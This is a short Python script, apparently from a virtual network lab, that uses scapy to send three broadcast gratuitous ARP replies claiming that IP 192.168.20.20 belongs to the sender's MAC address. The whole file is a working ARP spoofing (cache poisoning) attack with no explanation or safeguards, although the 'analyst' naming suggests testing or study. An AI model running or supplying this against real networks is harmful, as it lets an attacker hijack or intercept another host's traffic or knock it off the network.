#!/usr/bin/env python3
from scapy.all import ARP, Ether, sendp

IFACE = "enp0s9"
VICTIM_IP = "192.168.20.20"
ANALYST_MAC = "08:00:27:69:13:91"

packet = Ether(src=ANALYST_MAC, dst="ff:ff:ff:ff:ff:ff") / ARP(
    op=2,
    hwsrc=ANALYST_MAC,
    psrc=VICTIM_IP,
    hwdst="ff:ff:ff:ff:ff:ff",
    pdst=VICTIM_IP,
)

sendp(packet, iface=IFACE, count=3, inter=1, verbose=True)
